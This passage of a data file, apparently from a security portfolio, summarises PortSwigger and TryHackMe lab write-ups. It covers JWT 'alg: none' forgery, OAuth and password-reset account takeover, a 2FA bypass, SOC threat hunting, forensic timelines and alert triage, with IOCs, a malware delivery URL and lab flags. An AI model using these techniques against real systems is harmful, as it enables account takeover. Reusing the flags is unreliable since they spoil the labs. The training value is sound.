      "Always call jwt.verify() (not jwt.decode()) using the server's cryptographic verification key on every request",
    ],
  },
  "jwt-flawed-signature": {
    verdict: "JWT signature verification bypassed via alg: none algorithm confusion attack",
    severity: "Critical",
    facts: [
      { label: "Platform", value: "PortSwigger Web Security Academy" },
      { label: "Vulnerability", value: "JWT 'alg: none' Signature Bypass · CWE-347" },
      { label: "Modified Header", value: "{\"alg\": \"none\", \"typ\": \"JWT\"}" },
    ],
    chain: [
      { step: "Captured wiener's session JWT in Burp Suite" },
      { step: "Modified the JWT header to \"alg\": \"none\" and the payload to \"sub\": \"administrator\"", technique: "T1078" },
      { step: "Stripped the signature bytes after the second dot (leaving the trailing dot) and accessed /admin to delete carlos" },
    ],
    response: [
      "Explicitly whitelist allowed signing algorithms (e.g., algorithms: ['RS256']) and reject 'none' in the JWT verifier",
    ],
  },
  "oauth-implicit-flow-bypass": {
    verdict: "Account takeover on /authenticate by tampering email to carlos@carlos-montoya.net in OAuth implicit flow",
    severity: "Critical",
    facts: [
      { label: "Platform", value: "PortSwigger Web Security Academy" },
      { label: "Vulnerability", value: "OAuth 2.0 Implicit Flow Broken Token Binding · CWE-287" },
      { label: "Endpoint", value: "POST /authenticate" },
    ],
    chain: [
      { step: "Completed OAuth login as wiener and inspected POST /authenticate in Burp Proxy HTTP History" },
      { step: "Observed the client sending {\"email\",\"username\",\"token\"} where the backend never verified that the access token belonged to that email", technique: "T1190" },
      { step: "Changed email to carlos@carlos-montoya.net in Burp Repeater and used the returned session cookie to take over carlos's account", technique: "T1078" },
    ],
    response: [
      "Migrate from OAuth Implicit Flow to Authorization Code Flow with PKCE, and verify the user identity server-side against the OAuth provider's /userinfo endpoint",
    ],
  },
  "2fa-simple-bypass": {
    verdict: "2FA step bypassed via forced browsing to /my-account after primary password login",
    severity: "High",
    facts: [
      { label: "Platform", value: "PortSwigger Web Security Academy" },
      { label: "Vulnerability", value: "2FA Authentication State Bypass (Forced Browsing) · CWE-287" },
      { label: "Endpoint", value: "GET /login2 → GET /my-account" },
    ],
    chain: [
      { step: "Logged in with carlos's primary credentials and was redirected to GET /login2 for the 4-digit 2FA code" },
      { step: "Observed in Burp Suite that a fully authenticated session cookie was already issued before 2FA verification", technique: "T1078" },
      { step: "Requested GET /my-account directly, bypassing the /login2 2FA screen completely" },
    ],
    response: [
      "Do not issue an authenticated session token until both primary authentication and MFA verification are completed",
    ],
  },
  "password-reset-broken-logic": {
    verdict: "Account takeover of carlos by tampering the hidden username parameter during password reset submission",
    severity: "Critical",
    facts: [
      { label: "Platform", value: "PortSwigger Web Security Academy" },
      { label: "Vulnerability", value: "Password Reset Unbound Token Logic Flaw · CWE-640" },
      { label: "Endpoint", value: "POST /forgot-password?temp-forgot-password-token=..." },
    ],
    chain: [
      { step: "Requested a legitimate password reset for controlled user wiener and opened the reset link from the email client" },
      { step: "Intercepted the password submission POST request in Burp Repeater and noticed temp-forgot-password-token was not bound to username=wiener", technique: "T1190" },
      { step: "Changed username=wiener to username=carlos with a new password, overwriting carlos's password and taking over his account", technique: "T1098" },
    ],
    response: [
      "Cryptographically bind every password reset token to the single user ID that requested it in the backend database, and ignore client-supplied username fields",
    ],
  },
  "threat-intelligence-for-soc": {
    verdict: "Compromised internal host (10.10.196.49) and 12 sinkholed domains (including twizt.ru) identified via Kibana, Uncoder.io, Sigma & ElastAlert",
    severity: "High",
    facts: [
      { label: "Platform", value: "TryHackMe · Threat Intelligence for SOC" },
      { label: "SIEM / Index", value: "Elastic Stack (Kibana) · filebeat-* (2023-02-14 to 2023-02-17)" },
      { label: "Compromised Host", value: "10.10.196.49 (48 IOC hits across 7 unique C2 IPs)" },
      { label: "DNS Sinkhole IP", value: "192.168.5.13 (115 hits across 12 unique domains)" },
      { label: "Tools", value: "Kibana, Uncoder.io, Sigma Rules, ElastAlert, SSH / Linux CLI" },
    ],
    chain: [
      { step: "Normalized a raw defanged IOC feed (11 unique IPv4s) in Uncoder.io and queried Kibana (destination.ip), isolating 48 hits from host 10.10.196.49", technique: "T1071" },
      { step: "Tracked 21 outbound connections to 185.224.128.215 and HTTP port 80 connections to 107.175.202.151", technique: "T1071.001" },
      { step: "Queried DNS telemetry for agrosaoxe.info (11 hits) and sinkhole IP 192.168.5.13 (115 hits across 12 malicious domains)", technique: "T1071.004" },
      { step: "Translated a DNS Sinkhole Sigma rule into an ElastAlert rule (~/elastalert/rules/sinkhole.yaml) and generated 40 alerts across 7 domains including twizt.ru" },
    ],
    iocs: [
      { type: "ip", value: "10.10.196.49", note: "Compromised internal host" },
      { type: "ip", value: "185.224.128.215", note: "External C2 IP (21 connections)" },
      { type: "ip", value: "107.175.202.151", note: "External C2 IP (TCP port 80)" },
      { type: "ip", value: "192.168.5.13", note: "Internal DNS sinkhole resolver" },
      { type: "domain", value: "agrosaoxe.info", note: "Sinkholed malicious domain (11 queries)" },
      { type: "domain", value: "twizt.ru", note: "Malicious .ru domain flagged by ElastAlert" },
    ],
    detection: [
      {
        title: "Kibana KQL — DNS Sinkhole & IOC Feed Hunting",
        lang: "kql",
        code: `destination.ip:("135.181.103.89" OR "185.224.126.215" OR "185.224.128.215" OR "107.175.202.151")
dns.question.name: "agrosaoxe.info"
dns.answers.data: "192.168.5.13"`,
      },
    ],
    response: [
      "Isolate host 10.10.196.49 for full endpoint forensic triage and malware eradication",
      "Block all 11 external C2 IPv4 indicators at the perimeter firewall and route newly discovered C2 domains to the DNS sinkhole (192.168.5.13)",
      "Deploy the Sigma-derived ElastAlert rule in production to trigger real-time SOC alerts whenever internal hosts query sinkholed domains",
    ],
  },
  "ir-timeline-analysis": {
    verdict: "Reconstructed Windows & Linux breach timelines via Plaso (Log2Timeline, Pinfo, Psort) and Timesketch, uncovering cron persistence (app.py) and SSH compromise on PID 1669",
    severity: "High",
    facts: [
      { label: "Platform", value: "TryHackMe · IR Timeline Analysis" },
      { label: "Analysis Host", value: "10.129.151.23 (DFIR_Timelines_v3 · SSH & Timesketch :8080)" },
      { label: "Evidence Files", value: "Jimmy_timeline.plaso, Forensic_Image_b4dm755.E01, Timeline_Challenge.plaso (.dd)" },
      { label: "Events Parsed", value: "482,017 (Jimmy) · 48 (B4DM755) · 824,802 across 189,100 sources (Challenge)" },
      { label: "Tools", value: "Plaso (log2timeline v20240308, pinfo.py, psort.py), Timesketch, grep" },
    ],
    chain: [
      { step: "Audited Jimmy_timeline.plaso with pinfo.py (4,982 event sources, 482,017 total events, 50 firefox_history events) and processed Forensic_Image_b4dm755.E01 via log2timeline --storage-file & psort to pinpoint /interview.txt creation at 14:02:34 UTC" },
      { step: "Analyzed Jimmy Supertimeline in Timesketch across 48 data types and 34,870 EVTX Gap Analysis entries, uncovering a Bing search for 'how to disappear without a trace?' and Microsoft Antimalware Service execution (MsMpEng.exe)", technique: "T1070" },
      { step: "Examined Timeline_Challenge.plaso (189,100 sources, 824,802 events, 14,718 dpkg events, 5,408 tags with login_failed highest) by exporting challenge_events.csv via psort.py" },
      { step: "Identified a persistent cronjob executing /usr/bin/python3 /var/opt/app/app.py under user smokey", technique: "T1053.003" },
      { step: "Correlated auth.log and systemd_journal records for sshd[1669], confirming failed login attempts followed by an accepted SSH login for user smokey from 10.10.147.234:39802", technique: "T1110.001" },
    ],
    timeline: [
      { time: "2021-12-07 01:04:30 UTC", event: "CRON[711] executes /usr/bin/python3 /var/opt/app/app.py as user smokey" },
      { time: "2021-12-07 02:16:24 UTC", event: "/var/opt/app/app.py file stat Modification & Creation timestamps recorded (UID 1000)" },
      { time: "2023-03-30 22:52:52 UTC", event: "Content Modification Time recorded for TSK:/interview.txt in B4DM755 image" },
      { time: "2023-03-31 14:02:34 UTC", event: "Creation Time (Birth) & Last Access Time (14:02:36 UTC) recorded for TSK:/interview.txt" },
      { time: "2024-03-27 06:15:30 UTC", event: "sshd[1669]: PAM authentication failure for user smokey from 10.10.147.234 port 39802" },
      { time: "2024-03-27 06:15:47 UTC", event: "sshd[1669]: Accepted password for user smokey from 10.10.147.234 port 39802 ssh2 (session opened)" },
    ],
    iocs: [
      { type: "ip", value: "10.10.147.234", note: "Attacker IP performing SSH brute force & login as smokey (port 39802)" },
      { type: "account", value: "smokey", note: "Compromised Linux account running persistent cronjob & SSH session (PID 1669)" },
      { type: "file", value: "/var/opt/app/app.py", note: "Python script executed repeatedly via smokey's cronjob" },
      { type: "file", value: "C:\\Program Files\\Microsoft Security Client\\MsMpEng.exe", note: "Microsoft Antimalware Service binary in Jimmy Supertimeline" },
      { type: "file", value: "/interview.txt", note: "Target artifact in Forensic_Image_b4dm755.E01 (created 14:02:34 UTC)" },
      { type: "hash", value: "a2407e0f3c80d01d2369f15e2b8aa279e790eaa0b1d20ab71cd35c2c7f5aee71", note: "Timesketch event hash for successful SSH login on PID 1669" },
    ],
    detection: [
      {
        title: "Plaso (Log2Timeline, Pinfo & Psort) — Forensic Timeline Extraction & Filtering",
        lang: "bash",
        code: `# Inspect Plaso storage metadata & parser counts
pinfo.py /home/analyst/Desktop/Timelines/Task4/Jimmy_timeline.plaso | grep "Total :"
pinfo.py /home/analyst/Desktop/Timelines/Task4/Jimmy_timeline.plaso | grep "firefox_history"
pinfo.py /home/analyst/Desktop/Timelines/Task6/Timeline_Challenge.plaso

# Generate Plaso supertimeline from E01 image & export to CSV
log2timeline.py --storage-file Forensic_Image_b4dm755.plaso Forensic_Image_b4dm755.E01
psort.py -o dynamic -w b4dm755.csv Forensic_Image_b4dm755.plaso
grep -i "interview.txt" b4dm755.csv

# Export Challenge timeline & hunt cron persistence and SSH PID 1669
psort.py -o dynamic -w challenge_events.csv Timeline_Challenge.plaso
grep -a -i "app.py" challenge_events.csv
grep -a -i "sshd" challenge_events.csv | grep -a "1669"`,
      },
    ],
    response: [
      "Remove the unauthorized cronjob entry for user smokey and quarantine /var/opt/app/app.py for reverse engineering",
      "Terminate active sessions for user smokey, rotate credentials, and block attacker IP 10.10.147.234 at the host and perimeter firewalls",
      "Enforce SSH key-based authentication with fail2ban rate limiting and monitor /var/log/auth.log and systemd-journald in real time",
    ],
  },

 "soc-l1-alert-triage": {
    verdict: "Triaged 3 pending SIEM alerts (2 False Positives, 1 True Positive): isolated a masqueraded LummaStealer payload (cats2025.mp4.exe) on LPT-HR-009 while filtering benign Zoom (5.8 GB) and developer GitHub (facebook/react) traffic",
    severity: "High",
    facts: [
      { label: "Platform", value: "TryHackMe · SOC Level 1 (SOC Team Internals)" },
      { label: "SIEM Queue", value: "5 total alerts (2 pre-closed, 3 awaiting L1 triage)" },
      { label: "Priority 1 (Critical)", value: "Potential Data Exfiltration (5.8 GB to zoom.us) → False Positive" },
      { label: "Priority 2 (High)", value: "Double-Extension File Creation (cats2025.mp4.exe on LPT-HR-009) → True Positive (LummaStealer)" },
      { label: "Priority 3 (Low)", value: "Download from GitHub Repository (facebook/react by G.Chandler on LPT-IT-063) → False Positive" },
      { label: "Tools", value: "TryHackMe SIEM Simulator · VirusTotal OSINT" },
    ],
    chain: [
      { step: "Reviewed the 5 alerts on the SOC dashboard and inspected the closed 'Unusual VPN Login Location' alert for CFO M.Clark (IP 45.8.112.7 in Japan, confirmed vacation login — False Positive by T.Ross L1)", technique: "T1078" },
      { step: "Reviewed the pre-closed 'Bruteforce Attack from External' alert (Medium, confirmed True Positive by J.Adams L2)", technique: "T1110" },
      { step: "Applied L1 prioritization methodology: filtered for unresolved alerts ('Awaiting action'), sorted by Severity (Critical → High → Medium → Low), and ordered by Time (Oldest → Newest)" },
      { step: "Priority 1 — 'Potential Data Exfiltration' (Critical): Assigned to You (L1) & set to In Progress; checked destination zoom.us on VirusTotal (0/92 Clean, MarkMonitor Inc.); verified symmetric 5.8 GB sent / 5.2 GB received video meeting bandwidth; closed as False Positive (Flag: THM{looks_like_lots_of_zoom_meetings})" },
      { step: "Priority 2 — 'Double-Extension File Creation' (High): User S.Conway on LPT-HR-009 downloaded cats2025.mp4.exe via chrome.exe from https://freecatvideoshd.monster/cats2025.mp4.exe (flagged Suspicious by alphaMountain.ai on VirusTotal)", technique: "T1566.002" },
      { step: "Masqueraded double-extension binary C:\\Users\\S.Conway\\Downloads\\cats2025.mp4.exe (MD5: 14d8486f3f63875ef93cfd240c5dc10b) flagged 51/71 on VirusTotal as trojan.msil/lummastealer (h0t.exe, 1.17 MB); closed as True Positive (Flag: THM{how_could_this_user_fall_for_it?})", technique: "T1036.007" },
      { step: "Evaluated user execution risk of the downloaded LummaStealer info-stealer executable on HR endpoint LPT-HR-009", technique: "T1204.002" },
      { step: "Priority 3 — 'Download from GitHub Repository' (Low): Developer G.Chandler on LPT-IT-063 (VPN/DEVELOPERS) accessed https://github.com/facebook/react (0/93 Clean on VirusTotal); closed as False Positive with detection rule-tuning recommendation (Flag: THM{should_we_allow_github_for_devs?})" },
    ],
    timeline: [
      { time: "2025-03-21 11:53", event: "Bruteforce Attack from External (Medium) — Closed as True Positive by J.Adams (L2)" },
      { time: "2025-03-21 12:40", event: "Unusual VPN Login Location (Medium) — User M.Clark from 45.8.112.7 (Japan vs. United States); closed as False Positive by T.Ross (L1)" },
      { time: "2025-03-21 13:02", event: "Download from GitHub Repository (Low) — G.Chandler on LPT-IT-063 (VPN/DEVELOPERS) accesses https://github.com/facebook/react; triaged as Priority 3 (False Positive)" },
      { time: "2025-03-21 13:30", event: "Potential Data Exfiltration (Critical) — 5.8 GB sent and 5.2 GB received to zoom.us; triaged as Priority 1 (False Positive)" },
      { time: "2025-03-21 13:58", event: "Double-Extension File Creation (High) — chrome.exe under S.Conway on LPT-HR-009 creates C:\\Users\\S.Conway\\Downloads\\cats2025.mp4.exe; triaged as Priority 2 (True Positive — LummaStealer)" },
    ],
    iocs: [
      { type: "hash", value: "14d8486f3f63875ef93cfd240c5dc10b", note: "cats2025.mp4.exe (MD5) — 51/71 Malicious on VirusTotal (trojan.msil/lummastealer)" },
      { type: "hash", value: "86d50a7fc8d245876b791efe85eb7f64cd48b9e9648b4bf8bee22dbae66fe3aa", note: "cats2025.mp4.exe / h0t.exe (SHA-256, 1.17 MB)" },
      { type: "url", value: "https://freecatvideoshd.monster/cats2025.mp4.exe", note: "Mark-of-the-Web (MotW) payload delivery URL (flagged Suspicious by alphaMountain.ai)" },
      { type: "domain", value: "freecatvideoshd.monster", note: "Malicious payload delivery domain" },
      { type: "file", value: "C:\\Users\\S.Conway\\Downloads\\cats2025.mp4.exe", note: "Masqueraded double-extension executable on LPT-HR-009" },
      { type: "account", value: "S.Conway", note: "Targeted HR user on host LPT-HR-009" },
      { type: "ip", value: "45.8.112.7", note: "Benign VPN login IP in Japan (CFO M.Clark on vacation)" },
      { type: "domain", value: "zoom.us", note: "Benign video conferencing domain (0/92 Clean on VirusTotal)" },
      { type: "url", value: "https://github.com/facebook/react", note: "Official React repository accessed by G.Chandler on LPT-IT-063 (0/93 Clean)" },
    ],
    detection: [
      {
        title: "SIEM Analyst Comments & Captured Triage Flags",
        lang: "text",
        code: `# Priority 1: Potential Data Exfiltration (Critical -> False Positive)
Comment: false positive due to domain not malicious to virustotal and its meeting room so meetings and videos consume bandwidth
Flag 1:  THM{looks_like_lots_of_zoom_meetings}

# Priority 2: Double-Extension File Creation (High -> True Positive)
Comment: hash is confirmed malicious according to virustotal threat intel
         recommendation: add the url to threat intel or filter conent from this website or block url to not be compromised after upcoming traffic and tune rules
Flag 2:  THM{how_could_this_user_fall_for_it?}

# Priority 3: Download from GitHub Repository (Low -> False Positive)
Comment: url and domain confirmed clean according to virustotal
         reccomend: tune github detection rule because its noise so tune it or remove it complelty or block github completly
Flag 3:  THM{should_we_allow_github_for_devs?}`,
      },
    ],
    response: [
      "Escalate LPT-HR-009 (user S.Conway) to SOC L2 for immediate endpoint containment, removal of C:\\Users\\S.Conway\\Downloads\\cats2025.mp4.exe, and credential rotation for LummaStealer exposure",
      "Block freecatvideoshd.monster on the web proxy/DNS filter and blacklist MD5 14d8486f3f63875ef93cfd240c5dc10b / SHA-256 86d50a7fc8d245876b791efe85eb7f64cd48b9e9648b4bf8bee22dbae66fe3aa in the EDR",
      "Tune the 'Potential Data Exfiltration' SIEM rule to allowlist verified conferencing domains (zoom.us) and tune the 'Download from GitHub Repository' rule for developer subnets (VPN/DEVELOPERS) to reduce alert fatigue",
    ],
    lessons: "Systematic L1 triage requires strict queue ordering (unresolved alerts only → highest severity first → oldest timestamp first) paired with contextual OSINT verification: a Critical 5.8 GB data spike to zoom.us is benign conferencing traffic, whereas a High double-extension download (.mp4.exe) delivers a live LummaStealer infection.",
  },
};

